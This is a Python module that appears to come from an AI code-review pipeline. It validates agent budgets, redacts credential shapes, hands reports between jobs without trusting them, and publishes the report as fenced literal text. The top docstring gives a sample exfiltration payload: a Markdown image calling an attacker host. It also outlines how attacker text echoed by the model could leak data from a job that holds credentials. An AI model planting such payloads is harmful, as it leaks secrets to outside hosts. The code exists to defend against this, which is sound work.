"""An agent's review report: its record, its handoff between jobs, and its summary.

Decision 0100: provider- and agent-neutral. An agent adapter translates whatever its
agent produced into an ``ExecutionResult`` (or ``AgentReport`` directly); the neutral
core owns budget validation and completion classification (``evaluate_execution``),
structured execution facts on ``AgentReport`` (``usage``, ``budget``, ``coverage``,
``diagnostic``, ``budget_exhausted``, ``provider_complete``), bounding, atomic
``meta.json`` handoff persistence, and summary rendering. Everything after adapter
translation is the same for every agent and every provider.

**The summary is literal text.** A summary is public and renders Markdown, including
images, so a report that echoes attacker-supplied text could carry
`![](https://attacker/?q=...)`, fetched when the page renders, with no click: an
exfiltration channel out of a credential-bearing job (Decision 0094 rule 22). So the
report is published as literal text inside one fenced block owned here. Nothing inside a
code fence is interpreted, so no image, link or scheme in the report can cause a fetch.

That shape replaced one that scanned for fences and escaped only the lines it believed
were outside them. It was wrong twice: a fence opened inside a list item is closed by
the next unindented line, because that line cannot continue the item lazily, and the
scanner passed an image through. The fence is instead chosen **longer than the longest
run of backticks anywhere in the report**, so no line in it can close the block -- one
invariant, checkable in one line, rather than a container-aware parser. The cost is
accepted: headings are not headings and references are not links.

**The handoff is untrusted.** The job that writes it ran the model, so the job that
reads it reads it through a directory descriptor, without following links, as bounded
regular files, and treats anything unexpected as an unavailable report. The status
record is written last, after the whole report: a cancelled job can still upload what
it wrote, and a report cut off mid-write must not travel beside `complete`.
"""

from __future__ import annotations

import errno
import math
import os
import pathlib
import re
import stat
import unicodedata
from collections.abc import Iterable, Sequence
from typing import NamedTuple

STATUSES = frozenset({"complete", "incomplete", "unavailable"})
COVERAGES = frozenset({"unknown", "unverified", "verified"})
BUDGET_COMPLIANCES = frozenset(
    {"compliant", "exceeded", "unknown", "unconfigured", "config_error"}
)
# What a summary shows of a report.
REPORT_BYTES = 65536
# What the delivering job receives. Three UTF-8 bytes can carry one UTF-16 unit, so a
# text cut here still holds more than a comment's 60,000-unit budget, and that comment's
# own truncation notice stays true. The reader accepts at most 256 KiB.
HANDOFF_BYTES = 192 * 1024
_HANDOFF_READ_BYTES = 256 * 1024
_DIAGNOSTIC_RENDER_BYTES = 4096
_DIAGNOSTIC_META_BYTES = 16384
_PROVIDER_STATUS_META_BYTES = 4096
_MIN_FENCE = 3
_BACKTICK_RUN = re.compile(r"`+")
# What a credential is made of, for running a match on to the end of its word.
_TOKEN_CHARACTER = re.compile(r"[A-Za-z0-9_-]")
# What counts as invisible is decided by category, not by a list: an enumerated class
# missed tag characters, the soft hyphen and others, and a token split by one survived
# redaction (a review finding on #353). Every control, format, surrogate, private-use and
# unassigned code point, and the line and paragraph separators, except a newline and a
# tab. These categories hold no character a review needs to show as itself.
_INVISIBLE_CATEGORIES = frozenset({"Cc", "Cf", "Cs", "Co", "Cn", "Zl", "Zp"})
# And the invisible characters whose category is a visible one: the combining grapheme
# joiner, Hangul fillers, Khmer inherent vowels, Mongolian free variation selectors and
# the variation selectors.
_INVISIBLE_EXTRA = frozenset(
    {"\u034f", "\u115f", "\u1160", "\u17b4", "\u17b5", "\u3164", "\uffa0"}
    | {chr(code) for code in range(0x180B, 0x1810)}
    | {chr(code) for code in range(0xFE00, 0xFE10)}
    | {chr(code) for code in range(0xE0100, 0xE01F0)}
)
_KEPT = frozenset("\n\t")

SecretPattern = tuple[re.Pattern[str], str]

# Credential shapes no single platform owns. Each adapter adds the shapes its own
# platform issues, so a new provider or agent brings its tokens without a core change.
GENERIC_SECRET_PATTERNS: tuple[SecretPattern, ...] = (
    (re.compile(r"(?:AKIA|ASIA)[A-Z0-9]{16}"), "AWS key id"),
    (re.compile(r"xox[abpsr]-[A-Za-z0-9-]{10,}"), "Slack token"),
    (
        re.compile(
            r"eyJ[A-Za-z0-9_-]{10,2000}\.eyJ[A-Za-z0-9_-]{10,4000}\.[A-Za-z0-9_-]{10,2000}"
        ),
        "JWT",
    ),
    (
        re.compile(
            r"-----BEGIN [A-Z ]{0,40}PRIVATE KEY-----"
            r"(?:(?!-----BEGIN [A-Z ]{0,40}PRIVATE KEY-----)[\s\S]){0,16384}?"
            r"-----END [A-Z ]{0,40}PRIVATE KEY-----",
        ),
        "private key",
    ),
)

_DEFAULT_UNAVAILABLE_REASON = "The review finished, but its report is unavailable."
_NO_FINAL_TEXT_REASON = "The reviewer produced no final text."
_STATIC_UNAVAILABLE_REASONS = frozenset(
    {
        _DEFAULT_UNAVAILABLE_REASON,
        "The review finished, but its required handoff metadata is missing.",
        "The review finished, but its handoff metadata is invalid or unreadable.",
        "The review handoff contained contradictory or unverified metadata.",
        _NO_FINAL_TEXT_REASON,
        "The execution output was not a list of turns.",
        (
            "The reviewer produced no execution output: it failed before writing\n"
            "one, so there is nothing to publish. The job's logs hold the reason."
        ),
    }
)


def _invisible(character: str) -> bool:
    """Return whether ``character`` cannot be seen as itself in a public output."""
    if character in _KEPT:
        return False
    return (
        character in _INVISIBLE_EXTRA
        or unicodedata.category(character) in _INVISIBLE_CATEGORIES
    )


def _escaped(character: str) -> str:
    """Return ``character`` as a visible escape, or itself if it can be seen."""
    if not _invisible(character):
        return character
    code = ord(character)
    return f"\\u{code:04x}" if code <= 0xFFFF else f"\\U{code:08x}"


def _widened(pattern: re.Pattern[str], skeleton: str) -> list[tuple[int, int]]:
    """Return ``pattern``'s matches in ``skeleton``, each run on to the end of its word."""
    spans = []
    reach = -1
    for match in pattern.finditer(skeleton):
        start, end = match.span()
        if end <= start or end <= reach:
            continue
        if _TOKEN_CHARACTER.match(skeleton[end - 1]):
            while end < len(skeleton) and _TOKEN_CHARACTER.match(skeleton[end]):
                end += 1
        reach = end
        spans.append((start, end))
    return spans


def _redacted(text: str, patterns: Iterable[SecretPattern]) -> tuple[str, int]:
    """Return ``text`` with every credential shape redacted, and how many were.

    Matched on the text with invisible characters removed, then applied to the text as
    written, so a token split by one is still redacted rather than escaped into view.
    """
    kept = [index for index, character in enumerate(text) if not _invisible(character)]
    skeleton = "".join(text[index] for index in kept)
    spans = sorted(
        (kept[start], kept[end - 1] + 1, kind)
        for pattern, kind in patterns
        for start, end in _widened(pattern, skeleton)
    )
    parts: list[str] = []
    position = 0
    count = 0
    for start, end, kind in spans:
        if start < position:
            position = max(position, end)
            continue
        parts.extend((text[position:start], f"[redacted: {kind}]"))
        position = end
        count += 1
    parts.append(text[position:])
    return "".join(parts), count


class ExecutionBudget(NamedTuple):
    """Configured execution budget for an agent run."""

    max_turns: int | None = None


class ExecutionUsage(NamedTuple):
    """Measured execution usage reported by a provider."""

    turns: int | None = None
    cost_usd: float | None = None
    provider_status: str | None = None


class ExecutionResult(NamedTuple):
    """Provider-neutral normalized outcome of an agent execution."""

    provider_complete: bool
    report_text: str = ""
    partial_text: str = ""
    diagnostic: str = ""
    usage: ExecutionUsage | None = None
    budget_exhausted: bool = False


class AgentReport(NamedTuple):
    """What an agent produced, as every later step needs it.

    ``status`` is ``complete`` (the agent finished and said so), ``incomplete`` (it
    produced text but did not finish) or ``unavailable`` (there is no report, and
    ``reason`` says why). ``cut`` says the text was shortened before it got here.

    A NamedTuple rather than a dataclass: the repository's test harness imports scripts
    by path without registering them in `sys.modules`, and a dataclass with postponed
    annotations resolves its module through `sys.modules` at class creation.
    """

    status: str
    text: str
    cut: bool
    reason: str = ""
    usage: ExecutionUsage | None = None
    budget: ExecutionBudget | None = None
    coverage: str = "unknown"
    diagnostic: str = ""
    budget_exhausted: bool = False
    provider_complete: bool | None = None
    budget_compliance: str = "unconfigured"


def _is_valid_nonneg_int(value: object) -> bool:
    return isinstance(value, int) and not isinstance(value, bool) and value >= 0


def _valid_nonneg_cost(value: object) -> tuple[bool, float | None]:
    if value is None:
        return True, None
    if not isinstance(value, (int, float)) or isinstance(value, bool):
        return False, None
    try:
        parsed = float(value)
    except OverflowError:
        return False, None
    if not math.isfinite(parsed) or parsed < 0:
        return False, None
    return True, parsed


def _sanitize_usage(
    usage: ExecutionUsage | None,
) -> tuple[bool, ExecutionUsage | None, str]:
    if usage is None:
        return True, None, ""
    valid = True
    turns: int | None = None
    if usage.turns is not None:
        if _is_valid_nonneg_int(usage.turns):
            turns = usage.turns
        else:
            valid = False
    cost_ok, cost_usd = _valid_nonneg_cost(usage.cost_usd)
    if not cost_ok:
        valid = False
    provider_status: str | None = None
    if usage.provider_status is not None:
        if isinstance(usage.provider_status, str):
            provider_status = usage.provider_status
        else:
            valid = False
    sanitized = (
        ExecutionUsage(
            turns=turns,
            cost_usd=cost_usd,
            provider_status=provider_status,
        )
        if (turns is not None or cost_usd is not None or provider_status is not None)
        else None
    )
    return valid, sanitized, "" if valid else "Execution usage telemetry is invalid."


def _format_turns_part(turns: int | None, configured_turns: int | None) -> str | None:
    if turns is None:
        return (
            f"configured_turns={configured_turns}"
            if configured_turns is not None
            else None
        )
    suffix = f"/{configured_turns}" if configured_turns is not None else ""
    return f"turns={turns}{suffix}"


def format_usage(
    usage: ExecutionUsage | None, budget: ExecutionBudget | None = None
) -> str:
    """Render a concise human-readable usage summary from structured facts."""
    mt = budget.max_turns if budget is not None else None
    configured_turns = mt if isinstance(mt, int) and not isinstance(mt, bool) else None
    rt = usage.turns if usage is not None else None
    turns = rt if rt is not None and _is_valid_nonneg_int(rt) else None
    cost_ok, cost_usd = (
        _valid_nonneg_cost(usage.cost_usd) if usage is not None else (True, None)
    )
    if not cost_ok:
        cost_usd = None
    if turns is None and cost_usd is None and configured_turns is None:
        return ""
    parts: list[str] = []
    turns_part = _format_turns_part(turns, configured_turns)
    if turns_part is not None:
        parts.append(turns_part)
    if (
        usage is not None
        and isinstance(usage.provider_status, str)
        and usage.provider_status
    ):
        parts.append(f"subtype={usage.provider_status}")
    if cost_usd is not None:
        parts.append(f"cost_usd={cost_usd:.4f}")
    if not parts:
        return ""
    return "Execution usage: " + ", ".join(parts) + "."


def _bounded_render_diagnostic(text: str) -> str:
    escaped = "".join(_escaped(ch) for ch in text)
    encoded = escaped.encode("utf-8")
    if len(encoded) <= _DIAGNOSTIC_RENDER_BYTES:
        return escaped
    truncated = encoded[:_DIAGNOSTIC_RENDER_BYTES].decode("utf-8", "ignore")
    return f"{truncated}\n[diagnostic truncated]"


def _is_valid_positive_budget(budget: ExecutionBudget | None) -> bool:
    if budget is None or budget.max_turns is None:
        return True
    return (
        isinstance(budget.max_turns, int)
        and not isinstance(budget.max_turns, bool)
        and budget.max_turns > 0
    )


def _incomplete_coverage_note(
    budget_exhausted: bool,
    budget_compliance: str,
    provider_complete: bool | None = None,
) -> str | None:
    if budget_exhausted:
        return (
            "Coverage: unknown/unverified (execution budget exceeded; "
            "remaining scope may be unexamined)."
        )
    if budget_compliance == "unknown":
        return (
            "Coverage: unknown/unverified (execution usage is missing under a "
            "configured budget; compliance is unknown)."
        )
    if budget_compliance == "config_error":
        return (
            "Coverage: unknown/unverified (execution budget configuration is invalid)."
        )
    if provider_complete is False:
        return (
            "Coverage: unknown/unverified (execution ended without provider "
            "completion)."
        )
    return None


def _empty_incomplete_report(
    result: ExecutionResult,
    budget: ExecutionBudget | None,
    budget_exhausted: bool,
    usage_line: str,
    diagnostic: str,
    budget_compliance: str,
) -> AgentReport:
    if budget_exhausted:
        body = (
            "The reviewer exhausted its execution budget before emitting a "
            "final report; coverage is unknown/unverified."
        )
        if usage_line:
            body = f"{body}\n\n{usage_line}"
        return AgentReport(
            "incomplete",
            body,
            False,
            usage=result.usage,
            budget=budget,
            coverage="unknown",
            diagnostic=diagnostic,
            budget_exhausted=True,
            provider_complete=result.provider_complete,
            budget_compliance=budget_compliance,
        )
    if budget_compliance in ("unknown", "config_error"):
        sections = [_NO_FINAL_TEXT_REASON]
        if usage_line:
            sections.append(usage_line)
        coverage_note = _incomplete_coverage_note(
            budget_exhausted,
            budget_compliance,
            result.provider_complete,
        )
        if coverage_note:
            sections.append(coverage_note)
        return AgentReport(
            "incomplete",
            "\n\n".join(sections),
            False,
            usage=result.usage,
            budget=budget,
            coverage="unknown",
            diagnostic=diagnostic,
            budget_exhausted=False,
            provider_complete=result.provider_complete,
            budget_compliance=budget_compliance,
        )
    return unavailable(
        _NO_FINAL_TEXT_REASON,
        usage=result.usage,
        budget=budget,
        diagnostic=diagnostic,
        budget_exhausted=budget_exhausted,
        provider_complete=result.provider_complete,
        budget_compliance=budget_compliance,
    )


def _append_incomplete_text_sections(
    sections: list[str], partial: str, report: str
) -> None:
    if partial and report and partial != report:
        sections.append(f"Terminal result:\n{report}")
        sections.append(f"Earlier assistant evidence (unverified):\n{partial}")
    elif partial or report:
        sections.append(partial or report)


def _incomplete_report(
    result: ExecutionResult,
    budget: ExecutionBudget | None,
    budget_exhausted: bool,
    usage_line: str,
    *,
    budget_compliance: str = "unconfigured",
    config_error: str | None = None,
    secret_patterns: Sequence[SecretPattern] = (),
) -> AgentReport:
    diagnostic = result.diagnostic.strip()
    partial = result.partial_text.strip()
    report = result.report_text.strip()
    if not partial and not report and not diagnostic and not config_error:
        return _empty_incomplete_report(
            result,
            budget,
            budget_exhausted,
            usage_line,
            diagnostic,
            budget_compliance,
        )

    safe_diagnostic = (
        _redact_and_escape(diagnostic, secret_patterns) if diagnostic else ""
    )
    sections = [s for s in (usage_line,) if s]
    if config_error:
        sections.append(f"Configuration error: {config_error}")
    coverage_note = _incomplete_coverage_note(
        budget_exhausted,
        budget_compliance,
        result.provider_complete,
    )
    if coverage_note:
        sections.append(coverage_note)
    if safe_diagnostic:
        sections.append(
            f"Terminal diagnostic: {_bounded_render_diagnostic(safe_diagnostic)}"
        )
    _append_incomplete_text_sections(sections, partial, report)

    stored_diagnostic = safe_diagnostic or (
        f"Configuration error: {config_error}" if config_error else ""
    )
    return AgentReport(
        "incomplete",
        "\n\n".join(sections),
        False,
        usage=result.usage,
        budget=budget,
        coverage="unknown",
        diagnostic=stored_diagnostic,
        budget_exhausted=budget_exhausted,
        provider_complete=result.provider_complete,
        budget_compliance=budget_compliance,
    )


def _evaluate_budget_state(
    result: ExecutionResult,
    budget: ExecutionBudget | None,
    effective_config_error: str | None,
    *,
    usage_valid: bool = True,
) -> tuple[bool, str, bool]:
    if effective_config_error:
        return result.budget_exhausted, "config_error", False
    if budget is None or budget.max_turns is None:
        compliance = "exceeded" if result.budget_exhausted else "unconfigured"
        complete = (
            result.provider_complete and not result.budget_exhausted and usage_valid
        )
        return result.budget_exhausted, compliance, complete
    if result.budget_exhausted or (
        result.usage is not None
        and result.usage.turns is not None
        and result.usage.turns > budget.max_turns
    ):
        return True, "exceeded", False
    if not usage_valid or result.usage is None or result.usage.turns is None:
        return False, "unknown", False
    return False, "compliant", result.provider_complete


def evaluate_execution(
    result: ExecutionResult,
    budget: ExecutionBudget | None = None,
    *,
    config_error: str | None = None,
    secret_patterns: Iterable[SecretPattern] = (),
) -> AgentReport:
    """Apply provider-neutral execution policy to a normalized ``ExecutionResult``."""
    patterns = tuple(secret_patterns)
    effective_config_error = config_error
    if not effective_config_error and not _is_valid_positive_budget(budget):
        effective_config_error = "ExecutionBudget.max_turns must be a positive integer."
    stored_budget = None if effective_config_error else budget

    usage_valid, sanitized_usage, usage_error = _sanitize_usage(result.usage)
    diagnostic = result.diagnostic.strip()
    if usage_error:
        diagnostic = f"{diagnostic}; {usage_error}" if diagnostic else usage_error

    sanitized_result = ExecutionResult(
        provider_complete=result.provider_complete,
        report_text=result.report_text,
        partial_text=result.partial_text,
        diagnostic=diagnostic,
        usage=sanitized_usage,
        budget_exhausted=result.budget_exhausted,
    )

    budget_exhausted, budget_compliance, complete = _evaluate_budget_state(
        sanitized_result,
        budget,
        effective_config_error,
        usage_valid=usage_valid,
    )

    usage_line = format_usage(sanitized_usage, stored_budget)

    if not complete:
        return _incomplete_report(
            sanitized_result,
            stored_budget,
            budget_exhausted,
            usage_line,
            budget_compliance=budget_compliance,
            config_error=effective_config_error,
            secret_patterns=patterns,
        )

    safe_diagnostic = _redact_and_escape(diagnostic, patterns) if diagnostic else ""
    if not sanitized_result.report_text.strip():
        return unavailable(
            _NO_FINAL_TEXT_REASON,
            usage=sanitized_usage,
            budget=stored_budget,
            diagnostic=safe_diagnostic,
            budget_exhausted=False,
            provider_complete=True,
            budget_compliance=budget_compliance,
        )
    body = (
        f"{usage_line}\n\n{sanitized_result.report_text}"
        if usage_line
        else sanitized_result.report_text
    )
    return AgentReport(
        "complete",
        body,
        False,
        usage=sanitized_usage,
        budget=stored_budget,
        coverage="unknown",
        diagnostic=safe_diagnostic,
        budget_exhausted=False,
        provider_complete=True,
        budget_compliance=budget_compliance,
    )


def unavailable(
    reason: str,
    *,
    usage: ExecutionUsage | None = None,
    budget: ExecutionBudget | None = None,
    diagnostic: str = "",
    budget_exhausted: bool = False,
    provider_complete: bool | None = None,
    budget_compliance: str = "unconfigured",
) -> AgentReport:
    """Return a report that says there is no report, and why."""
    return AgentReport(
        "unavailable",
        "",
        False,
        reason,
        usage=usage,
        budget=budget,
        coverage="unknown",
        diagnostic=diagnostic,
        budget_exhausted=budget_exhausted,
        provider_complete=provider_complete,
        budget_compliance=budget_compliance,
    )


def for_handoff(report: AgentReport) -> AgentReport:
    """Return ``report`` cut to what the handoff carries, the cut stated.

    Stated rather than inferred from length: sanitising can shrink a text below any
    length the reader would notice (a review finding on #353).
    """
    if report.status == "unavailable":
        return AgentReport(
            "unavailable",
            "",
            False,
            report.reason,
            usage=report.usage,
            budget=report.budget,
            coverage=report.coverage,
            diagnostic=report.diagnostic,
            budget_exhausted=report.budget_exhausted,
            provider_complete=report.provider_complete,
            budget_compliance=report.budget_compliance,
        )
    encoded = report.text.encode("utf-8")
    if len(encoded) <= HANDOFF_BYTES:
        return report
    text = encoded[:HANDOFF_BYTES].decode("utf-8", "ignore")
    return AgentReport(
        report.status,
        text,
        True,
        report.reason,
        usage=report.usage,
        budget=report.budget,
        coverage=report.coverage,
        diagnostic=report.diagnostic,
        budget_exhausted=report.budget_exhausted,
        provider_complete=report.provider_complete,
        budget_compliance=report.budget_compliance,
    )


def _redact_and_escape(
    text: str,
    secret_patterns: Sequence[SecretPattern] = (),
) -> str:
    cleaned, _ = _redacted(text, (*GENERIC_SECRET_PATTERNS, *secret_patterns))
    return "".join(_escaped(ch) for ch in cleaned)


def write_handoff(report: AgentReport, directory: pathlib.Path) -> None:
    """Write ``report`` into ``directory``, created here, its status record last.

    Created exclusively and never through a link: a directory that already exists was
    not made by this step. The status is the commit record, so it is written after the
    whole report.

    Each file is written whole under a staging name and only then renamed into place,
    so a reader finds it whole or not at all. A cut report's record is two lines, and
    its first line alone is a valid record of an uncut one: written in place, an
    interruption between them was read back as a finished, uncut review (a review finding on #353).
    """
    bounded = for_handoff(report)
    record = f"{bounded.status}\ntruncated\n" if bounded.cut else f"{bounded.status}\n"
    directory.mkdir(parents=True)
    flags = os.O_WRONLY | os.O_CREAT | os.O_EXCL | os.O_NOFOLLOW
    for name, content in (("report.txt", bounded.text), ("status", record)):
        staged = directory / f".{name}.partial"
        descriptor = os.open(staged, flags, 0o644)
        with os.fdopen(descriptor, "w", encoding="utf-8") as stream:
            stream.write(content)
        # Atomic on one filesystem: the published name appears with all its bytes.
        os.rename(staged, directory / name)


def _read_bounded(name: str, directory: int) -> str | None:
    """Return a regular file's text, bounded, or None for anything else."""
    try:
        descriptor = os.open(
            name,
            os.O_RDONLY | os.O_NOFOLLOW | getattr(os, "O_NONBLOCK", 0),
            dir_fd=directory,
        )
    except OSError as error:
        if error.errno in (errno.ENOENT, errno.ELOOP, errno.ENOTDIR):
            return None
        raise
    try:
        if not stat.S_ISREG(os.fstat(descriptor).st_mode):
            return None
        raw = os.read(descriptor, _HANDOFF_READ_BYTES + 1)
    finally:
        os.close(descriptor)
    if len(raw) > _HANDOFF_READ_BYTES:
        return None
    try:
        return raw.decode("utf-8")
    except UnicodeDecodeError:
        # The writer writes UTF-8, so bytes that are not are a corrupted handoff, and
        # decoded with replacement they read as a finished review (a review finding on
        # #353).
        return None


def read_handoff(directory: pathlib.Path) -> AgentReport:
    """Return the handed-over report, or an unavailable one for anything odd.

    A missing directory is the normal case of a reviewing job that ended before it
    handed anything over, so it is a report that says so rather than an error.
    """
    missing = unavailable("The review finished, but its report is unavailable.")
    try:
        descriptor = os.open(
            directory, os.O_RDONLY | getattr(os, "O_DIRECTORY", 0) | os.O_NOFOLLOW
        )
    except OSError:
        return missing
    try:
        status = _read_bounded("status", descriptor)
        text = _read_bounded("report.txt", descriptor)
    except OSError:
        # Present but unreadable is still no report: the poster must say so rather
        # than fail before posting anything (a review finding on #353).
        return missing
    finally:
        os.close(descriptor)
    # The status record: its first line, then `truncated` when the writer cut the
    # report. Anything else is not a record this module writes.
    lines = [] if status is None else status.split("\n")
    if (
        text is None
        or not lines
        or lines[0] not in STATUSES
        or [line for line in lines[1:] if line] not in ([], ["truncated"])
    ):
        return missing
    if lines[0] == "unavailable":
        return missing
    return AgentReport(lines[0], text, "truncated" in lines[1:])


def enclosing_fence(text: str) -> str:
    """Return a backtick fence no line of ``text`` can close.

    CommonMark closes a fenced block at a line whose first non-space run is the same
    character and **at least as long** as the opening one. A fence longer than the
    longest run of backticks anywhere in ``text`` therefore has no possible closing
    line, whatever containers -- lists, blockquotes -- the text puts around it.
    """
    longest = max((len(run) for run in _BACKTICK_RUN.findall(text)), default=0)
    return "`" * max(_MIN_FENCE, longest + 1)


def neutralise(text: str) -> str:
    """Return ``text`` as literal content of a fenced block nothing can escape."""
    fence = enclosing_fence(text)
    # `text` as the info string, so a renderer applies no syntax highlighting and, more
    # to the point, treats the content as data rather than as a language it knows.
    return f"{fence}text\n{text}\n{fence}"


def is_over_budget_provider_success(report: AgentReport) -> bool:
    """Return whether ``report`` is a provider-declared success rejected by budget."""
    if report.provider_complete is not True:
        return False
    return (
        report.budget_exhausted
        or report.budget_compliance == "exceeded"
        or (
            report.usage is not None
            and report.usage.turns is not None
            and report.budget is not None
            and report.budget.max_turns is not None
            and report.usage.turns > report.budget.max_turns
        )
    )


_PROVIDER_INCOMPLETE_DETAILS = {
    "exceeded": (
        "the execution did not\nmeet the configured execution budget and is not "
        "admissible as a\ncomplete review. Coverage is unknown/unverified unless "
        "independently\nestablished; treat the output below as advisory evidence only."
    ),
    "unknown": (
        "budget compliance is\nunknown and the execution is not admissible as a "
        "complete review.\nCoverage is unknown/unverified unless independently "
        "established; treat\nthe output below as advisory evidence only."
    ),
    "config_error": (
        "the execution budget\nconfiguration is invalid and the execution is not "
        "admissible as a\ncomplete review. Coverage is unknown/unverified unless "
        "independently\nestablished; treat the output below as advisory evidence only."
    ),
}
_PROVIDER_INCOMPLETE_DEFAULT = (
    "budget compliance\ncould not be verified (unknown or invalid budget "
    "configuration),\nso the execution is not admissible as a complete review. "
    "Coverage\nis unknown/unverified unless independently established; treat the\n"
    "output below as advisory evidence only."
)


def _bounded_summary_text(
    text: str,
    secret_patterns: Sequence[SecretPattern],
) -> str:
    # Truncated *before* the block is built, so the cut can never land inside the
    # closing fence and leave the rest of the summary inside an unterminated block.
    redacted = _redact_and_escape(text, secret_patterns)
    encoded = redacted.encode("utf-8")
    if len(encoded) <= REPORT_BYTES:
        return redacted
    truncated = encoded[:REPORT_BYTES].decode("utf-8", "ignore")
    return f"{truncated}\n\n[report truncated at {REPORT_BYTES} bytes]"


def render_summary(
    report: AgentReport,
    *,
    reviewer: str,
    secret_patterns: Iterable[SecretPattern] = (),
) -> str:
    """Return the summary a reader sees for ``report``, from ``reviewer``."""
    patterns = tuple(secret_patterns)
    if report.status == "unavailable":
        if report.reason in _STATIC_UNAVAILABLE_REASONS:
            return f"## Review report unavailable\n\n{report.reason}\n"
        safe_reason = _bounded_summary_text(report.reason, patterns)
        return f"## Review report unavailable\n\n{neutralise(safe_reason)}\n"
    text = _bounded_summary_text(report.text, patterns)
    if report.status != "complete":
        if report.provider_complete is True:
            key = (
                "exceeded"
                if is_over_budget_provider_success(report)
                else report.budget_compliance
            )
            detail = _PROVIDER_INCOMPLETE_DETAILS.get(key, _PROVIDER_INCOMPLETE_DEFAULT)
            return (
                "## Review incomplete\n\n"
                f"The reviewer declared a successful result, but {detail}\n\n"
                f"{neutralise(text)}\n"
            )
        # The text is still shown -- it is the only evidence of what the run did -- but
        # never under a heading that calls it the review. A diagnostic and a report are
        # both non-empty strings, so the heading is the only thing that distinguishes
        # them for the reader.
        return (
            "## Review incomplete\n\n"
            "The reviewer did not finish: its execution ended without a successful\n"
            "result. What follows is the last text it produced, which may be a\n"
            "diagnostic or partial narration rather than findings. Treat the change as\n"
            "not reviewed.\n\n"
            f"{neutralise(text)}\n"
        )
    return (
        f"## {reviewer} review report\n\n"
        "Published by the repository, not by the reviewer's own integration. The report\n"
        "is shown as literal text: a summary is public and renders Markdown, so an image\n"
        "in reviewer output would be fetched at render time.\n\n"
        f"{neutralise(text)}\n"
    )
